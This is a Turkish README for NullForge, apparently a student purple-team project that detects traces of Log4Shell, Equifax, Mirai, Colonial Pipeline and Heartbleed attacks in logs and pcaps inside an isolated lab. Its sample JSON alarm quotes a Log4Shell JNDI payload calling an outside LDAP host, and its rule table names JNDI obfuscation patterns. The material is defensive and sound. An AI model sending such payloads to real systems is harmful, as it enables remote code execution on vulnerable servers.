# NullForge — Çok Olaylı Tespit Aracı

> *Break assumptions. Forge resilience.*
> Geri Dön ve Durdur · Bireysel Bitirme Projesi

**Olaylar:** Log4Shell · Equifax · Mirai · Colonial Pipeline · Heartbleed (5 gerçek olay)
**ATT&CK:** T1190, T1059, T1110, T1078(.001), T1105, T1133
**Tür:** Purple team / tespit mühendisliği · izole laboratuvar
**Dil:** Python 3.10+ (yalnızca standart kütüphane; arayüz için PySide6)

![NullForge paneli](docs/img/panel.jpg)

> ⚠️ **Etik çerçeve:** Bu depodaki tüm saldırı adımları yalnızca **izole,
> internete kapalı bir Docker laboratuvarında** ve kendi kurduğunuz hedeflere
> karşı çalıştırılır. Gerçek sistemler, kurum ağı veya internet **hedef
> alınmaz**. Gerçek zararlı yazılım indirilmez/çalıştırılmaz; saldırı
> simüle edilir. Araç tamamen **savunma** amaçlıdır.

---

## 0. Kapsam — 5 olay, tek panel

NullForge, yönergedeki olay kartlarının **beşini de** (tümünü) aynı tespit
çerçevesinde kapsar. Her olayın kendi detektörü, örnek verisi ve testleri vardır;
ortak parçalar `nfcore.py`'de toplanır (DRY). Masaüstü panelde sol bardan olay
seçilir.

| Olay | CVE / tür | ATT&CK | Detektör | Komut |
|------|-----------|--------|----------|-------|
| **Log4Shell** | CVE-2021-44228 | T1190 | `detector.py` | `python detector.py --input sample_data/attack_access.log --conn sample_data/attack_conn.log --pretty` |
| **Equifax** | CVE-2017-5638 (Struts2) | T1190 / T1059 | `equifax_detector.py` | `python equifax_detector.py --input sample_data/equifax_requests.log --proc sample_data/equifax_proc.log --pretty` |
| **Mirai** | IoT telnet botnet | T1110 / T1078.001 / T1105 | `mirai_detector.py` | `python mirai_detector.py --input sample_data/mirai_telnet.log --pretty` |
| **Colonial Pipeline** | Valid Accounts / VPN | T1133 / T1078 | `colonial_detector.py` | `python colonial_detector.py --input sample_data/colonial_auth.log --pretty` |
| **Heartbleed** | CVE-2014-0160 (pcap) | T1190 | `heartbleed_detector.py` | `python heartbleed_detector.py --input sample_data/heartbleed_attack.pcap --pretty` |

> **Heartbleed** kartın "zor" olanıdır: ek kütüphane olmadan **saf Python ile
> pcap/TLS paket ayrıştırması** yapar (Ethernet→IP→TCP→TLS→Heartbeat) ve
> "bildirilen yük uzunluğu > gerçek yük" anomalisini yakalar. Örnek pcap'ler
> `lab/make_heartbleed_pcap.py` ile üretilir.

Her detektör ≥3 kural (en az 1 imza + en az 1 davranış/eşik) ve aynı 6 alanlı
JSON alarm formatını üretir. Ayrıntı: `docs/07-ek-olaylar.md`.
Aşağıdaki bölümler referans olay **Log4Shell**'i ayrıntılı anlatır.

### Gerçekçi veri ve sonuçlar

Veri setleri oyuncak örnek değil; `lab/generate_datasets.py` (tohum=1337,
tekrarlanabilir) ile üretilen, **çoğunlukla iyi huylu arka plan trafiği içine
gömülü gerçek saldırı kampanyalarıdır**. Ölçülen sonuç:

| Olay | Girdi | Bulgu | Yanlış pozitif (temiz) |
|------|-------|-------|------------------------|
| Log4Shell | 319 istek | 112 | 0 |
| Equifax | 159 istek | 29 | 0 |
| Mirai | 170 olay | 139 | 0 |
| Colonial | 91 olay | 14 | 0 |
| Heartbleed | pcap | 32 | 0 |
| **Toplam** | | **326** | **0** |

Tam rapor: `docs/08-sonuc-raporu.md`. Veriyi yeniden üretmek için:
`python lab/generate_datasets.py` ve `python lab/make_heartbleed_pcap.py`.

Beş olayı tek komutla çalıştırıp özetlemek (ve temiz=0 kontrolü) için:

```powershell
python run_all.py --rules
```

### Sonuç grafiği ve sunum

![Olay başına bulgu](docs/img/deck-sonuc.png)

12 slaytlık sunum: `docs/NullForge-Sunum.pptx` (akış: `docs/06-sunum.md`).

---

## 1. Araç ne yapar?

`detector.py`, bir web sunucusunun **HTTP erişim loglarını** ve **giden
bağlantı kayıtlarını** okuyup Log4Shell sömürüsüne ait izleri **JSON alarm**
olarak üretir. Hiçbir saldırı gerçekleştirmez.

### 4 tespit kuralı

| # | Kural | Tür | ATT&CK | Ne yakalar? |
|---|-------|-----|--------|-------------|
| 1 | `jndi_signature` | İmza | T1190 | Loglarda açık `${jndi:...}` kalıbı |
| 2 | `jndi_obfuscation` | İmza | T1190 | Gizlenmiş/encode edilmiş jndi (`${lower:}`, `${::-}`, URL-encode) |
| 3 | `jndi_burst` | Eşik/davranış | T1190 | Tek IP'den kısa sürede çok jndi denemesi (tarama) |
| 4 | `outbound_ldap_rmi` | Davranış | T1190 | Uygulama sürecinden beklenmeyen giden LDAP/RMI (başarılı callback) |

> Yönerge **en az 3 kural** (biri imza, biri davranış/eşik) istiyor; burada
> 2 imza + 2 davranış/eşik = **4 kural** var.

### Alarm formatı (her alarm bir JSON nesnesi)

```json
{
  "timestamp": "2021-12-10T13:45:30+00:00",
  "source": "sample_data/attack_access.log:4",
  "rule_name": "jndi_signature",
  "attack_technique": "T1190",
  "severity": "high",
  "evidence": "[user_agent='${jndi:ldap://45.155.205.233:1389/Exploit}'] src_ip=45.155.205.233"
}
```

---

## 2. Hızlı başlangıç (lab olmadan, örnek veriyle)

Araç ek paket gerektirmez. Sadece Python 3.10+ yeterli.

```powershell
# Saldırılı veriyi tara (4 kural da ateşlenir)
python detector.py --input sample_data\attack_access.log --conn sample_data\attack_conn.log --pretty

# Temiz veriyi tara (0 alarm — yanlış pozitif yok)
python detector.py --input sample_data\clean_access.log --conn sample_data\clean_conn.log

# Alarmları JSON dosyasına yaz
python detector.py --input sample_data\attack_access.log --out alarms.json
```

### Testler

```powershell
python -m pytest -v              # pytest varsa (tum olaylar)
python tests\test_detector.py    # pytest yoksa: Log4Shell (9 test)
python tests\test_events.py      # pytest yoksa: Equifax/Mirai/Colonial/Heartbleed (9 test)
```

Beklenen: **18/18 test geçer** (9 Log4Shell + 9 ek olay). Her olayda saldırılı
veri kuralları tetikler, temiz veri hiç alarm üretmez (yanlış pozitif 0).

---

## 3. Gerçek lab ile (Docker)

İzole laboratuvar: zafiyetli uygulama + pasif LDAP gözlemcisi. İkisi de
internete kapalı `labnet` ağında çalışır.

```powershell
docker compose pull          # imajları önce çek
docker compose up -d         # lab'ı ayağa kaldır
.\lab\attack_replay.ps1      # saldırıyı izole hedefte yeniden canlandır
# Linux/macOS: bash lab/attack_replay.sh

# Üretilen gerçek callback logunu tara
python detector.py --conn lab\out\conn.log --pretty

docker compose down          # lab'ı kapat
```

- **Zafiyetli uygulama:** `ghcr.io/christophetd/log4shell-vulnerable-app`
  (bilinen, açık kaynak Log4Shell demo uygulaması).
- **fake-ldap:** Gelen bağlantıyı yalnızca **kaydeder**, hiçbir payload/kod
  servis etmez — yani RCE gerçekleşmez, sadece callback davranışı gözlemlenir.

---

## 3.5. NullForge masaüstü arayüzü (bonus)

Komut satırının yanında, aynı tespit motorunu kullanan koyu temalı bir
PySide6 paneli de var.

```powershell
pip install PySide6
python nullforge_gui.py
```

- Erişim/bağlantı logunu seç → **Taramayı Başlat**.
- Üst sayaçlar: Toplam / Critical / High / Medium / Low / tetiklenen kural.
- Bulgular tablosu + sağda **Kanıt/Detay** paneli (ATT&CK, kaynak, ham kanıt).
- "Örnek saldırı verisini yükle" ile tek tıkla demo, "JSON dışa aktar" ile kayıt.

> Arayüz detector.py'yi **import eder**; tespit mantığı tek yerde (DRY).
> Yönergedeki "basit bir web paneli" bonusunun masaüstü karşılığıdır.

## 4. Komut satırı seçenekleri

```
--input, -i     HTTP erişim logu (combined format)
--conn, -c      Giden bağlantı logu (opsiyonel)
--out, -o       Alarmları JSON dizi olarak dosyaya yaz
--pretty        İnsan-okur özet
--threshold     jndi_burst eşiği (varsayılan 5)
--window        jndi_burst zaman penceresi/sn (varsayılan 60)
```

---

## 5. Bilinen sınırlamalar

- `jndi_burst` zaman pencere mantığı log zaman damgasının ayrıştırılabilmesine
  dayanır; farklı log formatlarında zaman damgası okunamazsa yalın sayıya düşer.
- `outbound_ldap_rmi` kuralı port listesine dayanır; saldırgan
  standart olmayan bir callback portu (örn. 8080) kullanırsa bu kural kaçırabilir
  — bu yüzden HTTP tarafındaki imza/obfuscation kuralları ile birlikte çalışır
  (katmanlı savunma).
- Araç log tabanlıdır; şifreli (TLS) içerikteki payload'u göremez. Gerçek
  dünyada WAF/ters proxy loglarının çözülmüş hali beslenmelidir.
- `jndi_obfuscation` normalizasyonu tam bir Log4j yorumlayıcısı değildir;
  tespit için yeterli ama atlatma günü yeni varyantlar eklenebilir (bkz.
  `docs/04-atlatma-oz-degerlendirme.md`).

---

## 6. Proje yapısı

```
cyberlab_final/
├── detector.py                 # Log4Shell detektörü (4 kural)
├── equifax_detector.py         # Equifax / Struts2 OGNL (3 kural)
├── mirai_detector.py           # Mirai / telnet botnet (3 kural)
├── colonial_detector.py        # Colonial / VPN valid accounts (3 kural)
├── heartbleed_detector.py      # Heartbleed / TLS pcap (3 kural, saf Python)
├── nfcore.py                   # ortak çekirdek (Alarm, yükleyici, çıktı, hata sarmalayıcı)
├── nullforge_gui.py            # NullForge PySide6 paneli (5 olay seçici)
├── run_all.py                  # beş olayı tek komutla çalıştır + özetle
├── requirements.txt
├── docker-compose.yml          # izole lab
├── lab/
│   ├── Dockerfile
│   ├── fake_ldap_listener.py   # pasif LDAP/RMI gözlemcisi
│   ├── attack_replay.ps1 / .sh # izole hedefte saldırı replay
│   ├── make_heartbleed_pcap.py # örnek .pcap üretici (saf Python)
│   ├── generate_datasets.py    # gerçekçi veri seti üretici (seed=1337)
│   └── out/                    # üretilen conn.log (git'e girmez)
├── sample_data/                # her olay için saldırılı + temiz veri
│   ├── attack_access.log / attack_conn.log + clean_*  (Log4Shell)
│   ├── equifax_*  ·  mirai_*  ·  colonial_*            (log tabanlı)
│   └── heartbleed_attack.pcap / heartbleed_clean.pcap  (pcap)
├── tests/
│   ├── test_detector.py        # Log4Shell (9 test)
│   └── test_events.py          # Equifax/Mirai/Colonial/Heartbleed (9 test)
└── docs/
    ├── 01-EkA-olay-analizi.md
    ├── 02-tasarim-ve-mimari.md
    ├── 03-tespit-sonuc-tablosu.md
    ├── 04-atlatma-oz-degerlendirme.md
    ├── 05-EkB-final-rapor.md
    ├── 06-sunum.md
    ├── 07-ek-olaylar.md        # Equifax/Mirai/Colonial/Heartbleed analizleri
    ├── 08-sonuc-raporu.md      # ölçülen sonuçlar (326 bulgu, 0 yanlış pozitif)
    ├── NullForge-Sunum.pptx    # 12 slaytlık sunum
    ├── img/                    # panel + sunum ekran görüntüleri
    └── hoca-sorulari.md
```
